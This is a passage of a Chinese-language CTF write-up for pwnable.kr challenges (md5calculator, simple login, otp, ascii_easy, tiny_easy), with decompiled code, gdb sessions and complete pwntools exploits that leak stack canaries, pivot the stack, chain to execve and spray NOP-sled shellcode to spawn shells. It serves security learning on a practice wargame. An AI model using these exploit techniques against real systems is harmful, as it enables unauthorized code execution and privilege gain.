    // 读取最多 1024 字节到全局缓冲区 g_buf
  fgets(g_buf, 1024, stdin);
  memset(v3, 0, sizeof(v3));
    // 将 g_buf 中的 Base64 字符串解码，解码后的数据存入局部变量 v3（长度为 512 字节）
  v1 = Base64Decode(g_buf, v3);
    // 计算解码后数据的 MD5 值
  ptr = (char *)calc_md5(v3, v1);
  printf("MD5(data) : %s\n", ptr);
    // 释放由 calc_md5 分配的内存
  free(ptr);
  return __readgsdword(0x14u) ^ v4;
}
```

```c
int __cdecl Base64Decode(const char *a1, int a2)
{
  int v2; // eax
  int v3; // eax
  int v5; // [esp+2Ch] [ebp-1Ch]
  FILE *stream; // [esp+34h] [ebp-14h]
  int v7; // [esp+38h] [ebp-10h]
  int v8; // [esp+3Ch] [ebp-Ch]

  v5 = calcDecodeLength(a1);
  stream = (FILE *)fmemopen(a1, strlen(a1), &unk_8049272);
  v2 = BIO_f_base64();
  v7 = BIO_new(v2);
  v3 = BIO_new_fp(stream, 0);
  v8 = BIO_push(v7, v3);
  BIO_set_flags(v8, 256);
    // a2是传入地址，即 process_hash 里的 512 字节数组 v3
    // 读取的最大长度是 strlen(a1)，也就是Base64 字符串的长度
  *(_BYTE *)(a2 + BIO_read(v8, a2, strlen(a1))) = 0;
  BIO_free_all(v8);
  fclose(stream);
  return v5;
}
```

运行报错，因为缺少了32位`libcrypto-1.0.0`

由于经常要加载各种库，和libc，我新建了一个仓库，把32位和64位的不好得到的库都搜集了一下：

[https://github.com/TajangSec/binlib ↗](https://github.com/TajangSec/binlib)

> gdb调试手动加载库的程序：
>
> 1. 先`gdb ./md5calculator`启动
> 2. 在gdb里面设置：`set environment LD_PRELOAD=./libcrypto.so.1.0.0`
>
> 然后就可以用这个库运行程序了。
> {: .prompt-tip }

这题要读完代码才行，伪代码还是太难以看懂了。好在有AI，并且不算太复杂。

漏洞点如下：

1. 种子是当前时间戳，把脚本也放服务器上，确保时间一致，那么生成的序列可以得到。
2. `Myhash`使用了Canary值来计算，可以泄露
3. 主要漏洞在于`process_hash`里面，g_buf能存1024，而v3只有512，可以溢出。
4. `Base64Decode`写入base64编码后的长度到v3，而v3是512的，传入太长，解码后还是大于512的话，可以溢出。

> 关于Canary的值，我起初认为只能计算出`my_hash`函数的Canary值，而`process_hash`是自己栈帧的Canary，这个是没有参与计算的，那就算不出来，但Canary其实是一样的。
>
> **Canary 在同一个进程中是恒定的。**在同一个程序运行期间，所有函数的 Stack Canary（栈保护随机数）都是从同一个内存地址（在 32 位 Linux 上是 `gs:[0x14]`）读取的。所以这两个Canary都是同一个。

{: .prompt-tip }

这里先把脚本放在服务器上调试运行，连接上后获取当前时间，那么后续变量我们都能获得，根据程序显示的验证码，就计算出Canary值。

此时溢出，如鸟上青天，鱼入大海再也不受羁绊了

调试如下：

```console
pwndbg> stack
00:0000│ esp 0xffffd2b0 —▸ 0x804b0e0 (g_buf) ◂— 'S0tLSwo=\n'
01:0004│-224 0xffffd2b4 —▸ 0xffffd2cc ◂— 'KKKK\n'
02:0008│-220 0xffffd2b8 —▸ 0xf7ca9620 (_IO_2_1_stdin_) ◂— 0xfbad2288
03:000c│-21c 0xffffd2bc ◂— 0x41 /* 'A' */
04:0010│-218 0xffffd2c0 ◂— 0
05:0014│-214 0xffffd2c4 —▸ 0xf7a8378c ◂— 0x7c9d3dea
06:0018│-210 0xffffd2c8 ◂— 0x7c9d3dea
07:001c│ ebx 0xffffd2cc ◂— 'KKKK\n'
pwndbg> p/d $ebp - $ebx
$7 = 524
pwndbg> x/w $ebp - 0xc
0xffffd4cc:     -1324787200
```

v3在ebx那里，距离栈底524，canary在`$ebp - 0xc`是由伪代码里v4 的`[ebp-Ch]`得到的。

所以我们要填充512垃圾字符，填充canary（占了4字节）,再填充8字节垃圾字符，再填充ebp所在地址4字节，再填写需要ret的system地址，再填写system的返回地址，再填写参数地址。这就是溢出逻辑链。

还有一个问题是system的参数，程序没有PIE，而g_buf是全局变量，地址是固定的。由于g_buf存储的是base64编码后的内容，这里手动添加00截断，再添加`/bin/sh`到编码后的payload里面，这样Base64Decode遇到00就不会读取后面的内容。也能把前面的payload写入到v3。所以system的参数地址，要计算payload base64编码后的长度。base64是每3个字节转换成4个字节。payload长度是 512 + 4 + 12 + 4 + 4 + 4 = 540，base64后是720，加上00截断字节，就是721。所以参数地址应该是g_buf + 721

payload如下：

```python
# 完整溢出 payload
payload = [
    b'K' * 512,                # 1. 填满v3缓冲区
    p32(canary),               # 2. 原样填充Canary
    b'K' * (0x8 + 0x4),        # 3. 填充到旧EBP
    p32(system_addr),          # 4. 覆盖返回地址 → EIP = system
    p32(0xdeadbeef),           # 5. system的返回地址（随便填，没用）
    p32(binsh_addr)            # 6. ✅ system的参数：/bin/sh的地址（g_buf里的地址）
]
base64(payload)
payload += b'\x00'
payload += b'/bin/sh\x00'
```

还有个问题，由于python的随机函数random用的Mersenne Twister，而glibc 的 `rand()` 是线性同余算法，所以这里要保持同一种随机算法。通过`ctypes`库调用机器上的glibc。

exp：

```python
from pwn import *
from ctypes import *
import base64

context.log_level = 'debug'
libc = CDLL("libc.so.6")
io = remote('0', 9002)
elf = ELF('/home/md5calculator/md5calculator')
seed = libc.time(0)
libc.srand(seed)
rands = [0] * 10

# 我在这里卡了很久，因为原先是range(3,10)，因为这些参数参与了运算
# 但是我忽略了源代码中v2也被赋予了一次随机，但它没有参与运算
# 这里从2开始，保持随机序列一致
for i in range(2,10):
    rands[i] = libc.rand()
    print(rands[i])

io.recvuntil(b': ')
captcha = int(io.recvuntil(b'\n', drop = True))
print('Captcha: ', captcha)

# captcha = v6 - v8 + v9 + v10 + v4 - v5 + v3 + v7;
# v10 = captcha - (v6 - v8 + v9 + v4 - v5 + v3 + v7);
v10 = captcha - (rands[6] - rands[8] + rands[9] + rands[4] - rands[5] + rands[3] + rands[7])
# 防止溢出
canary = v10 & 0xFFFFFFFF
print('Canary: ', canary)
io.sendline(str(captcha).encode())
io.recvuntil(b'me!\n')

system = elf.plt['system']
param_addr = elf.symbols['g_buf'] + 721

payload = b'K' * 512 + p32(canary) + b'K' * 12 + p32(system) + p32(0xdeadbeef) + p32(param_addr)
payload = base64.b64encode(payload) + b'\x00' + b'/bin/sh\x00'

io.sendline(payload)
io.interactive()
```

哈哈哈，调试了两三天，才通，我太菜了。

flag：`M3ssing_w1th_st4ck_Pr0tector`

### simple login

> Can you get authentication from this server?
>
> ssh [simplelogin@pwnable.kr](mailto:simplelogin@pwnable.kr)
> -p2222 (pw: guest)

```console
simplelogin@ubuntu:~$ checksec simplelogin
[*] '/home/simplelogin/simplelogin'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
simplelogin@ubuntu:~$ nc 0 9003
Authenticate : 123456
hash : 7f4d4354b07bad9fa57083653d2ae7ac
ls
simplelogin@ubuntu:~$ ./simplelogin
Authenticate : 123456
hash : 70937deadd60264bda422003de65e350
simplelogin@ubuntu:~$ ./simplelogin
Authenticate : 123456
hash : 06df17d31d3a771fbd0dd6a7feb73533
```

返回的哈希每次不一样。

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char v4; // [esp+4h] [ebp-3Ch]
  int v5; // [esp+18h] [ebp-28h] BYREF
  _BYTE s[30]; // [esp+1Eh] [ebp-22h] BYREF
  unsigned int v7; // [esp+3Ch] [ebp-4h]

  memset(s, 0, sizeof(s));
  IO_setvbuf(stdout, 0, 2, 0);
  IO_setvbuf(stdin, 0, 1, 0);
  _printf("Authenticate : ", v4);
    // 接收最多30字节的字符串
  _isoc99_scanf("%30s", s);
    // 清空input，长度12，应该是全局变量
  memset(&input, 0, 0xCu);
  v5 = 0;
    // 把s解码后的长度存到v7，解码后的数据地址存到v5
  v7 = Base64Decode(s, &v5);
    // 大于12就出错
  if ( v7 > 0xC )
  {
    IO_puts("Wrong Length");
  }
  else
      // 从v5复制v7个字节到input
  {
    memcpy(&input, v5, v7);
      // v7传入auth，然后判定
    if ( auth(v7) == 1 )
      correct();
  }
  return 0;
}

_BOOL4 __cdecl auth(int a1)
{
  _BYTE v2[8]; // [esp+14h] [ebp-14h] BYREF
  char *s2; // [esp+1Ch] [ebp-Ch]
  int v4; // [esp+20h] [ebp-8h] BYREF

    // 把input指向的值复制a1个字节到v4指向的值
  memcpy(&v4, &input, a1);
    // 这里v2并没有值，他在计算什么？
  s2 = (char *)calc_md5(v2, 12);
  _printf("hash : %s\n", s2);
  return strcmp("f87cd601aa7fedca99018a8be88eda34", s2) == 0;
}

void __noreturn correct()
{
  if ( input == -559038737 )
  {
    IO_puts("Congratulation! you are good!");
    _libc_system("/bin/sh");
  }
  exit(0);
}
```

看到这里就差不多了，很明显解码后存到v5，长度最多12字节，把v5复制到input，auth函数把input复制给v4，可是v4显示[ebp-8h]，说明他离栈底很近，可以溢出，返回地址覆盖为correct函数的binsh就行。

调试：

```console
pwndbg> stack
00:0000│ esp 0xffffdb10 —▸ 0xffffdb30 ◂— 'KKKK\n'
01:0004│-024 0xffffdb14 —▸ 0x811eb40 (input) ◂— 'KKKK\n'
02:0008│-020 0xffffdb18 ◂— 5
03:000c│-01c 0xffffdb1c —▸ 0x8120aa8 —▸ 0x811b8d0 (main_arena+48) —▸ 0x8120be8 ◂— 0
04:0010│-018 0xffffdb20 —▸ 0x8120aa8 —▸ 0x811b8d0 (main_arena+48) —▸ 0x8120be8 ◂— 0
05:0014│-014 0xffffdb24 —▸ 0x81209e8 —▸ 0x811b8d0 (main_arena+48) —▸ 0x8120be8 ◂— 0
06:0018│-010 0xffffdb28 ◂— 5
07:001c│-00c 0xffffdb2c ◂— 5
pwndbg> p $ebp
$1 = (void *) 0xffffdb38
```

可以看到KKKK存在了0xffffdb30，与ebp差0x8，看一下system地址在0x08049284

```console
pwndbg> disass correct
Dump of assembler code for function correct:
   0x0804925f <+0>:     push   ebp
   0x08049260 <+1>:     mov    ebp,esp
   0x08049262 <+3>:     sub    esp,0x28
   0x08049265 <+6>:     mov    DWORD PTR [ebp-0xc],0x811eb40
   0x0804926c <+13>:    mov    eax,DWORD PTR [ebp-0xc]
   0x0804926f <+16>:    mov    eax,DWORD PTR [eax]
   0x08049271 <+18>:    cmp    eax,0xdeadbeef
   0x08049276 <+23>:    jne    0x8049290 <correct+49>
   0x08049278 <+25>:    mov    DWORD PTR [esp],0x80da651
   0x0804927f <+32>:    call   0x805c2d0 <puts>
   0x08049284 <+37>:    mov    DWORD PTR [esp],0x80da66f
   0x0804928b <+44>:    call   0x805b2b0 <system>
   0x08049290 <+49>:    mov    DWORD PTR [esp],0x0
   0x08049297 <+56>:    call   0x805a6a0 <exit>
End of assembler dump.
```

所以，发送8字节垃圾数据 + 4字节垃圾数据 + system地址，然后base64传入，这样不行的，因为我们只能输入12字节数据，最多覆盖到ebp

所以用到栈迁移技术，就是利用leave把栈迁移到可控的位置。

贴两个很好的教程：

- [https://www.cnblogs.com/max1z/p/15299000.html ↗](https://www.cnblogs.com/max1z/p/15299000.html)
- [https://www.uf4te.cn/posts/92acfead.html ↗](https://www.uf4te.cn/posts/92acfead.html)

讲得非常好。

所以，我们应该是8垃圾数据 + 4 跳转地址，但是跳到哪里可以有现成的栈呢，程序里面并没有，所以利用那8个垃圾数据制作栈

input内部结构：

```
AAAA
system
input地址
```

ebp被覆写为input地址，auth函数退出时候，leave（mov esp，ebp；pop ebp）的时候，esp也指向这个地址，然后pop ebp，此时ebp就指向input了，同时esp+0x4。随后的ret会返回到main函数。

经过一系列步骤，需要退出main函数，此时，leave，会导致esp指向input，然后pop ebp，导致ebp指向0xAAAA地址，同时，esp + 0x4，移动到了system上面，ret（pop eip），就把system赋给了eip，下一步就执行了system。

所以exp：

```python
from pwn import *
import base64

io = remote('0', 9003)

system = 0x08049284
input = 0x0811eb40
payload = b'A'*4 + p32(system) + p32(input)

io.sendline(base64.b64encode(payload))
io.interactive()
```

### otp

> I made a skeleton interface for one time password authentication system.
> I guess there are no security mistakes. could you take a look at it?
>
> Hint : no need to brute-force
>
> ssh [otp@pwnable.kr](mailto:otp@pwnable.kr)
> -p2222 (pw:guest)

这题只能用原生ssh连接，貌似禁止了termius那种有界面的转发。

```console
$ ./otp
usage : ./otp [passcode]
$ ./otp 123456
OTP generated.
OTP mismatch
$ checksec ./otp
[!] Could not populate PLT: Cannot allocate 1GB memory to run Unicorn Engine
[*] '/home/otp/otp'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>

int main(int argc, char* argv[]){
        char fname[128];
        unsigned long long otp[2];

        if(argc!=2){
                printf("usage : ./otp [passcode]\n");
                return 0;
        }

        int fd = open("/dev/urandom", O_RDONLY);
        if(fd==-1) exit(-1);

    	// uul是8字节长度，这里读取16字节，所以刚好两个元素
        if(read(fd, otp, 16)!=16) exit(-1);
        close(fd);

    	// 用随机数前八字节拼接生成唯一的临时文件路径
        sprintf(fname, "/tmp/%llu", otp[0]);
        FILE* fp = fopen(fname, "w");
        if(fp==NULL){ exit(-1); }
    	// 把随机数的后半段写入文件
        fwrite(&otp[1], 8, 1, fp);
        fclose(fp);

        printf("OTP generated.\n");

    	// 打开这个文件，把后半段写入passcode
        unsigned long long passcode=0;
        FILE* fp2 = fopen(fname, "r");
        if(fp2==NULL){ exit(-1); }
        fread(&passcode, 8, 1, fp2);
        fclose(fp2);

    	// 判断是否相等
        if(strtoul(argv[1], 0, 16) == passcode){
                printf("Congratz!\n");
                setregid(getegid(), getegid());
                system("/bin/cat flag");
        }
        else{
                printf("OTP mismatch\n");
        }

        unlink(fname);
        return 0;
}
```

没有漏洞，漏洞在于 普通用户能限制那个资源，他就只能取0，参考：[https://etenal.me/archives/972#C32 ↗](https://etenal.me/archives/972#C32)

ulimit使用：[https://www.linuxcool.com/ulimit ↗](https://www.linuxcool.com/ulimit)

由于限制进程的资源，如果在当前终端启动会报错，要在一个进程里面启动。可以用pwntools的pwnlib.tubes.process。但我这里就直接python得了

```console
$ python3
Python 3.10.12 (main, Feb  4 2025, 14:57:36) [GCC 11.4.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> import os
>>> os.system('ulimit -f 0')
0
>>> os.system('./otp 0')
OTP generated.
Congratz!
f1le_0peration_r3turn_value_matters
0
```

Etenal用的subprocess标准库

```python
import subprocess

p = subprocess.Popen(['/home/otp/otp',''],cwd='/home/otp',stderr=subprocess.STDOUT);
```

### ascii_easy

> We often need to make ‘printable-ascii-only’ exploit payload. You wanna try?
>
> hint : you don’t necessarily have to jump at the beggining of a function. try to land anywhere.
>
> ssh [ascii_easy@pwnable.kr](mailto:ascii_easy@pwnable.kr)
> -p2222 (pw:guest)

```console
ascii_easy@ubuntu:~$ checksec ./ascii_easy
[*] '/home/ascii_easy/ascii_easy'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

```c
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <fcntl.h>

#define BASE ((void*)0x5555e000)

// 判断是否是ASCII字符
int is_ascii(int c){
    if(c>=0x20 && c<=0x7f) return 1;
    return 0;
}

// 预留的漏洞函数，把参数复制给buf[20]
void vuln(char* p){
    char buf[20];
    strcpy(buf, p);
}

void main(int argc, char* argv[]){

    if(argc!=2){
        printf("usage: ascii_easy [ascii input]\n");
        return;
    }

    // 存储libc文件大小
    size_t len_file;
    // 文件状态结构体，用于获取文件信息
    struct stat st;
    int fd = open("/home/ascii_easy/libc-2.15.so", O_RDONLY);
    if( fstat(fd,&st) < 0){
        printf("open error. tell admin!\n");
        return;
    }

     // 获取libc文件的大小
    len_file = st.st_size;
    // 内存映射：将libc文件强制映射到固定地址BASE
    if (mmap(BASE, len_file, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE, fd, 0) != BASE){
        printf("mmap error!. tell admin\n");
        return;
    }

    int i;
    // 遍历所有输入字符，必须全为ASCII可打印字符
    for(i=0; i<strlen(argv[1]); i++){
        if( !is_ascii(argv[1][i]) ){
            printf("you have non-ascii byte!\n");
            return;
        }
    }

    printf("triggering bug...\n");
    setregid(getegid(), getegid());
    vuln(argv[1]);

}
```

看起来不难，不知道为什么那么多前置步骤，就是参数都要是可打印字符，复制给buf

调试：

```console
pwndbg> stack 20
00:0000│ esp     0xffbe5950 —▸ 0xffbe596c ◂— 'KKKK'
01:0004│-034     0xffbe5954 —▸ 0xffbe5d68 ◂— 'KKKK'
02:0008│-030     0xffbe5958 ◂— 0x410
03:000c│-02c     0xffbe595c —▸ 0x8049219 (vuln+12) ◂— add eax, 0x2de7
04:0010│-028     0xffbe5960 —▸ 0xf7d56e54 ◂— 0x205e /* '^ ' */
05:0014│-024     0xffbe5964 —▸ 0x804c000 (_GLOBAL_OFFSET_TABLE_) —▸ 0x804bf14 (_DYNAMIC) ◂— 1
06:0018│-020     0xffbe5968 —▸ 0xffbe5a40 ◂— 2
07:001c│ eax edx 0xffbe596c ◂— 'KKKK'
08:0020│-018     0xffbe5970 —▸ 0xffbe5a00 ◂— 0
09:0024│-014     0xffbe5974 —▸ 0xf7fa5004 (_dl_runtime_resolve+20) ◂— pop edx
0a:0028│-010     0xffbe5978 ◂— 1
0b:002c│-00c     0xffbe597c ◂— 0x68a35a00
0c:0030│-008     0xffbe5980 ◂— 0x410
0d:0034│-004     0xffbe5984 —▸ 0x804c000 (_GLOBAL_OFFSET_TABLE_) —▸ 0x804bf14 (_DYNAMIC) ◂— 1
0e:0038│ ebp     0xffbe5988 —▸ 0xffbe5a28 —▸ 0xf7fc9020 (_rtld_global) —▸ 0xf7fc9a40 ◂— 0
0f:003c│+004     0xffbe598c —▸ 0x8049394 (main+348) ◂— add esp, 0x10
10:0040│+008     0xffbe5990 —▸ 0xffbe5d68 ◂— 'KKKK'
11:0044│+00c     0xffbe5994 ◂— 0x410
```

可以看到覆盖ebp需要32字节

主要限制在于payload都要是可打印范围内的。

```console
ascii_easy@ubuntu:~$ objdump -d libc-2.15.so | grep system
objdump: Warning: Separate debug info file libc-2.15.so found, but CRC does not match - ignoring
objdump: Warning: Separate debug info file /home/ascii_easy/libc-2.15.so found, but CRC does not match - ignoring
   3e98f:       0f 85 c8 05 00 00       jne    3ef5d <__libc_system@@GLIBC_PRIVATE+0x8d>
   3ea06:       0f 85 61 05 00 00       jne    3ef6d <__libc_system@@GLIBC_PRIVATE+0x9d>
   3eb03:       0f 85 74 04 00 00       jne    3ef7d <__libc_system@@GLIBC_PRIVATE+0xad>
   3eb7b:       0f 85 0c 04 00 00       jne    3ef8d <__libc_system@@GLIBC_PRIVATE+0xbd>
   3ec47:       0f 85 50 03 00 00       jne    3ef9d <__libc_system@@GLIBC_PRIVATE+0xcd>
   3ec9d:       0f 85 0a 03 00 00       jne    3efad <__libc_system@@GLIBC_PRIVATE+0xdd>
   3ee54:       0f 85 63 01 00 00       jne    3efbd <__libc_system@@GLIBC_PRIVATE+0xed>
   3eebb:       0f 85 0c 01 00 00       jne    3efcd <__libc_system@@GLIBC_PRIVATE+0xfd>
0003eed0 <__libc_system@@GLIBC_PRIVATE>:
   3eef0:       74 26                   je     3ef18 <__libc_system@@GLIBC_PRIVATE+0x48>
   3eefa:       75 40                   jne    3ef3c <__libc_system@@GLIBC_PRIVATE+0x6c>
   3ef5b:       eb cd                   jmp    3ef2a <__libc_system@@GLIBC_PRIVATE+0x5a>
0011ca50 <svcerr_systemerr@@GLIBC_2.0>:
```

所以，system地址是0x3eef0 + 0x5555e000 = 0x5559cef0，但是ce和f0超出ASCII范围，这里用execve吧

```console
ascii_easy@ubuntu:~$ objdump -d ./libc-2.15.so  | grep '<execve'
objdump: Warning: Separate debug info file libc-2.15.so found, but CRC does not match - ignoring
objdump: Warning: Separate debug info file /home/ascii_easy/libc-2.15.so found, but CRC does not match - ignoring
   3edab:       e8 30 98 07 00          call   b85e0 <execve@@GLIBC_2.0>
000b85e0 <execve@@GLIBC_2.0>:
   b8616:       77 0b                   ja     b8623 <execve@@GLIBC_2.0+0x43>
   b8631:       eb e5                   jmp    b8618 <execve@@GLIBC_2.0+0x38>
   b86c4:       e8 17 ff ff ff          call   b85e0 <execve@@GLIBC_2.0>
   b876a:       e8 71 fe ff ff          call   b85e0 <execve@@GLIBC_2.0>
   b8802:       e8 d9 fd ff ff          call   b85e0 <execve@@GLIBC_2.0>
   b88c9:       e8 12 fd ff ff          call   b85e0 <execve@@GLIBC_2.0>
   b8967:       e8 74 fc ff ff          call   b85e0 <execve@@GLIBC_2.0>
   b8a32:       e8 a9 fb ff ff          call   b85e0 <execve@@GLIBC_2.0>
   b8c1b:       e8 c0 f9 ff ff          call   b85e0 <execve@@GLIBC_2.0>
   b8cda:       e8 01 f9 ff ff          call   b85e0 <execve@@GLIBC_2.0>
   b8e01:       e8 da f7 ff ff          call   b85e0 <execve@@GLIBC_2.0>
   b8ea8:       e8 33 f7 ff ff          call   b85e0 <execve@@GLIBC_2.0>
   d8b77:       e8 64 fa fd ff          call   b85e0 <execve@@GLIBC_2.0>
   d8eb5:       e8 26 f7 fd ff          call   b85e0 <execve@@GLIBC_2.0>
   d91ae:       e8 2d f4 fd ff          call   b85e0 <execve@@GLIBC_2.0>
   da486:       e8 55 e1 fd ff          call   b85e0 <execve@@GLIBC_2.0>
```

能用的是 `0x5555e000` + `0x000d8b77` = `0x55636b77`。

但是execve要求参数，第一个是程序路径，后两个是NULL

第一个参数应该是程序路径，但很遗憾找不到。所以这里思路是找个在ASCII范围内的字符串填进去。在`/tmp`创建同名程序，程序功能是调用shell

在找字符串的时候，IDA的String窗口显示不全，因为默认最短5字节，所以要在字符串窗口右键，点击setup，把5改成3。显示多一点。

在汇编窗口是按字节显示的字符串，如：

```console
.rodata:00158534                 db  61h ; a
.rodata:00158535                 db  63h ; c
.rodata:00158536                 db  74h ; t
.rodata:00158537                 db  69h ; i
.rodata:00158538                 db  6Fh ; o
.rodata:00158539                 db  6Eh ; n
.rodata:0015853A                 db    0
.rodata:0015853B                 db    0
.rodata:0015853C                 db    0
.rodata:0015853D                 db    0
.rodata:0015853E                 db    0
.rodata:0015853F                 db    0
.rodata:00158540                 db    3
.rodata:00158541                 db    0
.rodata:00158542                 db    0
.rodata:00158543                 db    0
.rodata:00158544                 db  74h ; t
.rodata:00158545                 db  61h ; a
.rodata:00158546                 db  67h ; g
```

对着开头地址按A，可以显示成完整字符串，如：

```console
.rodata:00158534 aAction         db 'action',0
.rodata:0015853B                 db    0
.rodata:0015853C                 db    0
.rodata:0015853D                 db    0
.rodata:0015853E                 db    0
.rodata:0015853F                 db    0
.rodata:00158540                 db    3
.rodata:00158541                 db    0
.rodata:00158542                 db    0
.rodata:00158543                 db    0
.rodata:00158544 aTag            db 'tag',0
```

这里使用tag，地址等于`0x5555e000` + `0x00158544` = `0x556b6544`

对于NULL指向0的地址就可以，但是一个参数也是4字节组成的，要求连续4个0，如

```console
.rodata:00158534 aAction         db 'action',0
.rodata:0015853B                 db    0  // 选这个地址
.rodata:0015853C                 db    0
.rodata:0015853D                 db    0
.rodata:0015853E                 db    0
.rodata:0015853F                 db    0
.rodata:00158540                 db    3
.rodata:00158541                 db    0
.rodata:00158542                 db    0
.rodata:00158543                 db    0
.rodata:00158544 aTag            db 'tag',0
```

地址等于 0x5555e000 + 0x0015853B = 0x556b653b

payload结构：

```
32字节垃圾
call execve
tag   // 因为上面是call 调用的，它会自动填充返回地址，这里不用写返回地址
null
null
```

由于写的路径是tag，所以我们需要编译一个tag的程序，内容是打开shell：

```console
ascii_easy@ubuntu:/tmp/as$ cat tag.c
#include <stdio.h>

int main(void) {
        system("/bin/bash");
        return 0;
}
ascii_easy@ubuntu:/tmp/as$ gcc tag.c -o tag
tag.c: In function ‘main’:
tag.c:4:9: warning: implicit declaration of function ‘system’ [-Wimplicit-function-declaration]
    4 |         system("/bin/bash");
      |         ^~~~~~
```

exp和演示：

```console
ascii_easy@ubuntu:/tmp/as$ cat exp.py
from pwn import *

base = 0x5555e000
call_execve = base + 0xd8b77
tag = base + 0x158544
null0 = base + 0x15853B

payload = b'K'*32 + p32(call_execve) + p32(tag) + p32(null0) + p32(null0)
arg = ['/home/ascii_easy/ascii_easy', payload]
p = process(executable='/home/ascii_easy/ascii_easy', argv=arg)

p.interactive()
ascii_easy@ubuntu:/tmp/as$ python3 exp.py
[+] Starting local process '/home/ascii_easy/ascii_easy': pid 4149057
[*] Switching to interactive mode
triggering bug...
$ cat ~/flag
ASCII_armor_is_a_real_pain_to_d3al_with!
```

做这题还是很波折的，没想到问题出在细节上，比如那个null要4个0。之前用的环境变量方法，也是相当麻烦。这道题也更新过几次，很多wp都是用不了的，这里感谢一个较新的wp：[https://h4ck.kr/?p=3273 ↗](https://h4ck.kr/?p=3273)

### tiny_easy

> I made a pretty difficult pwn task.
> However I also made a dumb rookie mistake and made it too easy :(
> This is based on real event :) enjoy.
>
> ssh [tiny_easy@pwnable.kr](mailto:tiny_easy@pwnable.kr)
> -p2222 (pw:guest)

运行了一下就段错误。

```console
tiny_easy@ubuntu:~$ checksec ./tiny_easy
[*] '/home/tiny_easy/tiny_easy'
    Arch:       i386-32-little
    RELRO:      No RELRO
    Stack:      No canary found
    NX:         NX disabled
    PIE:        No PIE (0x8048000)
```

静态链接的题目，ida打开啥也没有，只有start入口函数，调试发现是call edx导致的错误：

```console
────[ REGISTERS / show-flags off / show-compact-regs off ]────
 EAX  1
 EBX  0
 ECX  0
*EDX  0x6d6f682f ('/hom')
 EDI  0
 ESI  0
 EBP  0
 ESP  0xff96cdf8 ◂— 0
*EIP  0x8048058 ◂— call edx
────[ DISASM / i386 / set emulate off ]────
   0x8048054    pop    eax                      EAX => 1
   0x8048055    pop    edx                      EDX => 0xff96ed5b
   0x8048056    mov    edx, dword ptr [edx]     EDX, [0xff96ed5b] => 0x6d6f682f ('/hom')
 ► 0x8048058    call   edx                         <0x6d6f682f>

   0x804805a    add    byte ptr [eax], al
   0x804805c    add    byte ptr [eax], al
   0x804805e    add    byte ptr [eax], al
   0x8048060    add    byte ptr [eax], al
   0x8048062    add    byte ptr [eax], al
   0x8048064    add    byte ptr [eax], al
   0x8048066    add    byte ptr [eax], al
────[ STACK ]────
00:0000│ esp 0xff96cdf8 ◂— 0
01:0004│     0xff96cdfc —▸ 0xff96ed75 ◂— 'SHELL=/bin/bash'
02:0008│     0xff96ce00 —▸ 0xff96ed85 ◂— 'PWD=/home/tiny_easy'
03:000c│     0xff96ce04 —▸ 0xff96ed99 ◂— 'LOGNAME=tiny_easy'
04:0010│     0xff96ce08 —▸ 0xff96edab ◂— 'XDG_SESSION_TYPE=tty'
05:0014│     0xff96ce0c —▸ 0xff96edc0 ◂— '_=/usr/bin/gdb'
06:0018│     0xff96ce10 —▸ 0xff96edcf ◂— 'MOTD_SHOWN=pam'
07:001c│     0xff96ce14 —▸ 0xff96edde ◂— 'LINES=47'
```

eax是程序的绝对目录地址，然后把值赋给了edx，被寄存器截断成了/hom，这个东西调用当然报错。

了解一些进程知识：

Linux 进程刚启动时，栈长这样（32位）：

```console
esp ->
        argc
        argv[0]
        argv[1]
        ...
        NULL
        envp[0]
        envp[1]
        ...
```

所以这个程序第一条指令pop eax，就是把argc给了eax

第二条指令 pop edx，就是把argv[0]给了edx，这里的 `argv[0]` 不是字符串本身。而是char *argv[0]，也就是edx = 指向程序名字符串的地址

第三条指令 mov edx，[edx]就是把把 `argv[0]` 指向的字符串前4字节，当成一个地址赋给edx

程序路径是：/home/tiny_easy/tiny_easy 就变成了/hom，小端序存储为：6d6f682f，调用当然错

由于这个题目的输入只有环境变量，所以从环境变量下手。我们在环境变量里存一个shellcode，让argv[0]刚好指向这个shellcode。

如何控制argv[0]？这个是可以完全伪造的，Linux 下其实 execve 可以：

```c
execve(path, argv, envp)
```

其中argv[0]完全可以伪造：

```c
char *argv[] = { "KKKK", NULL };
execve("/home/tiny_easy", argv, envp);
```

这样的话argv[0] = “KKKK”，于是mov edx, [edx]就会取到0x4b4b4b4b，然后call 0x4b4b4b4b

此时目标是让argv[0]前四字节是环境变量地址，由于开了ASLR，地址不知道，这里要用到nop滑板的技术，就是指令指向nop，这是空操作，就会寻找下一条指令，如果我们填充大量nop，最后补充shellcode，那么我指向的地址刚好蒙中了其中的nop，那么它就会一路滑到shellcode。

那么蒙哪个地址呢？由于环境变量也在栈上，这里就蒙那个栈上的0xff96cdf8吧，ASLR随机看看能不能随机到这里。

还有一点，以前的题目源码能看到，pwnable.kr在读取flag前都有一行：`setregid(getegid(), getegid());`这是因为程序是锁uid的，所以生成shellcode之前也要有这个步骤。

exp：

```python
from pwn import *

# context.log_level = 'debug'
# 这一段是setregid(getegid(), getegid())，当然也可以通过 defuse.ca 编译好塞进来
shellcode = asm('''
    xor eax, eax
    mov al, 50
    int 0x80
    mov ebx, eax
    mov ecx, eax
    xor eax, eax
    mov al, 71
    int 0x80
        ''')
shellcode += asm(shellcraft.sh())
payload = asm('nop')* 4096 + shellcode

arg = [p32(0xff96cdf8)]
envp = {}
for i in range(20):
    envp[str(i)] = payload
for i in range(100):
    io = process(executable = "/home/tiny_easy/tiny_easy", argv=arg, env=envp)

    try:
        io.sendline(b'id')
        io.recvline()
    except:
        print(f"try: {i}")
        io.close()
        continue
    io.interactive()
```

运气最好一次，第二次就拿shell了，最差的是100次跑完都没有shell，我建议多执行几次。

好像要学学汇编了。

### dragon

> I made a RPG game for my little brother.
> But to trick him, I made it impossible to win.
